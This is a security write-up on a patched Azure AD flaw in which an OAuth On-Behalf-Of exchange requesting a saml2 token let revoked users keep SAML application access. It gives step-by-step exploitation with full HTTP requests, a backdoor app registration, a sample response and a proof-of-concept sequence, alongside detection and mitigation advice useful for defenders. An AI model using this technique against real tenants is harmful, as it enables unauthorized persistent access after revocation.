# Azure AD SAML Access Persistence via OAuth On-Behalf-Of Token Exchange

## Overview

Patched vulnerability in Azure Active Directory allowed user to retain SAML application access after their user assignment was revoked. By registering backdoor application consented to target SAML app and then using OAuth 2.0 On-Behalf-Of (OBO) flow with `requested_token_type: saml2`, attacker could obtain valid SAML tokens for applications they were no longer authorized to access. Bug bypassed user assignment enforcement during OBO token exchange. This technique enables persistence: malicious insider or compromised account retains access to sensitive SAML applications even after administrative revocation.

## Indicators of Vulnerability

- Azure AD tenant allows users to register their own applications (Azure AD → User Settings → App registrations → "Users can register applications" = Yes)
- tenant does not require admin consent for all application permissions
- registered application holds delegated or application permission referencing target SAML app's URI
- OBO token exchange requests with `requested_token_type=urn:ietf:params:oauth:token-type:saml2` succeed even for accounts removed from SAML app's user assignment list
- Azure AD audit logs show OBO token exchanges for `saml2` token type originating from unfamiliar applications

## Exploitation Methodology

### Step 1: Establish initial access and register backdoor application

While attacker's account still has valid user assignment to target SAML application:

1. Register new Azure AD application ("backdoor app") in tenant
2. Add API permissions granting backdoor app access to target SAML application's URI (e.g., `api://<saml-app-app-id>/.default` or SAML app URI)
3. Grant admin consent (or have attacker's account consent if permitted)

### Step 2: Wait for user assignment removal

Legitimate administrator removes attacker's user assignment from target SAML application. Now, attacker should no longer have access.

### Step 3: Obtain access token for backdoor application

```http
POST /<tenant-id>/oauth2/v2.0/token HTTP/1.1
Host: login.microsoftonline.com
Content-Type: application/x-www-form-urlencoded

grant_type=client_credentials
&client_id=<backdoor_app_client_id>
&client_secret=<backdoor_app_client_secret>
&scope=<saml_app_uri>/.default
```

### Step 4: Exchange for SAML2 token via OBO flow

Use backdoor application's access token to request SAML2 token for original SAML application on behalf of attacker's account:

```http
POST /<tenant-id>/oauth2/v2.0/token HTTP/1.1
Host: login.microsoftonline.com
Content-Type: application/x-www-form-urlencoded

grant_type=urn:ietf:params:oauth:grant-type:jwt-bearer
&client_id=<backdoor_app_client_id>
&client_secret=<backdoor_app_client_secret>
&assertion=<access_token_for_backdoor_app>
&scope=<saml_app_uri>/.default
&requested_token_type=urn:ietf:params:oauth:token-type:saml2
&requested_token_use=on_behalf_of
```

### Step 5: Use SAML token for IdP-initiated SSO

Response contains valid SAML assertion. Submit it directly to SAML application's Assertion Consumer Service (ACS) endpoint:

```http
POST /saml/acs HTTP/1.1
Host: target.example.com
Content-Type: application/x-www-form-urlencoded

SAMLResponse=<base64-encoded-saml-assertion>
```

Note: SP-initiated SSO is not affected because it requires `inResponseTo` matching specific `AuthnRequest` ID.

## Example Requests and Responses

**Step 4 OBO request (full):**

```http
POST /00000000-0000-0000-0000-000000000001/oauth2/v2.0/token HTTP/1.1
Host: login.microsoftonline.com
Content-Type: application/x-www-form-urlencoded

grant_type=urn%3Aietf%3Aparams%3Aoauth%3Agrant-type%3Ajwt-bearer
&client_id=<backdoor_app_client_id>
&client_secret=<backdoor_app_client_secret>
&assertion=eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiIsImtpZCI6Ii...   // Access token for backdoor app
&scope=https%3A%2F%2Ftarget-saml-app-uri%2F.default
&requested_token_type=urn%3Aietf%3Aparams%3Aoauth%3Atoken-type%3Asaml2   // Requests SAML2 output
&requested_token_use=on_behalf_of                                          // OBO flow marker
```

**Successful response:**

```json
{
  "token_type": "urn:ietf:params:oauth:token-type:saml2",
  "scope": "...",
  "expires_in": 3600,
  "access_token": "<base64-encoded SAML2 assertion>",
  // SAML assertion contains valid group claims and user attributes
  // even though user assignment was removed
}
```

## Validation and Impact Demonstration

**CONFIRM:** Remove test account's user assignment from target SAML application via Azure AD admin console. Confirm that direct login via standard SP-initiated SSO flow fails (403 or redirect to access denied). Then perform OBO token exchange — if SAML token is returned, bypass is confirmed.

**EXPLOIT:** Submit SAML assertion to ACS endpoint. Observe that application grants access and issues session for previously-revoked user.

**POC progression:**
1. Attacker registers `backdoor-app` while still assigned to `target-saml-app`
2. Admin removes attacker from `target-saml-app` user assignments
3. Attacker requests client_credentials token for `backdoor-app`
4. Attacker performs OBO exchange requesting `saml2` token type
5. Azure AD returns valid SAML assertion
6. Attacker posts assertion to ACS endpoint → session granted

## Key Takeaways

- This is persistence technique, not initial access technique — it requires window of legitimate access to consent backdoor application. Insider threat or initial compromise scenarios are primary risk.
- `requested_token_type: saml2` parameter in OBO flow is critical signal — monitor Azure AD Sign-in logs and token issuance audit events for this combination, especially from unfamiliar application registrations.
- flaw affected only IdP-initiated SSO; SP-initiated flows include nonce (`InResponseTo`) that ties SAML response to specific authentication request, preventing replay.
- Detection: audit Azure AD App Registrations for applications that hold permissions to sensitive SAML apps but are not recognized by application team. Review consent grants, particularly those made by non-admin users.
- Mitigation: set "Users can register applications" to No; require admin consent for all application permissions; periodically audit application consent grants.
- Severity: **P1** (authentication bypass / unauthorized access persistence) during window when vulnerability was present.
